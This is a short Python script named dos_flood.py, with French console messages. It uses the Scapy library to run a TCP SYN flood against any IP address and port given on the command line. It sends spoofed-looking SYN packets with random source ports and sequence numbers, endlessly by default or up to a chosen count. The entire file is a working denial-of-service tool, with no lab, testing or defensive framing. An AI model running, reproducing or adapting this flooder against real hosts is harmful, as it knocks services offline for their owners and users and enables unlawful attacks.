#!/usr/bin/env python3
import sys
import random
from scapy.all import IP, TCP, send, conf

conf.verb = 0

def syn_flood(target_ip, target_port, count=0):
    print(f"[*] Démarrage du SYN Flood vers {target_ip}:{target_port} (Ctrl+C pour arrêter)...")
    sent = 0
    try:
        while count == 0 or sent < count:
            src_port = random.randint(1024, 65535)
            seq_num = random.randint(1000, 900000000)
            pkt = IP(dst=target_ip) / TCP(sport=src_port, dport=target_port, flags="S", seq=seq_num)
            send(pkt)
            sent += 1
            if sent % 500 == 0:
                print(f"\r[+] Paquets TCP SYN envoyés : {sent}", end="", flush=True)
    except KeyboardInterrupt:
        print(f"\n[*] Arrêt du SYN Flood. Total envoyé : {sent} paquets.")

if __name__ == "__main__":
    if len(sys.argv) < 3:
        print("Usage: python3 dos_flood.py <IP_cible> <port_cible> [nombre_paquets_ou_0]")
        sys.exit(1)

    ip = sys.argv[1]
    port = int(sys.argv[2])
    max_pkts = int(sys.argv[3]) if len(sys.argv) > 3 else 0
    syn_flood(ip, port, max_pkts)
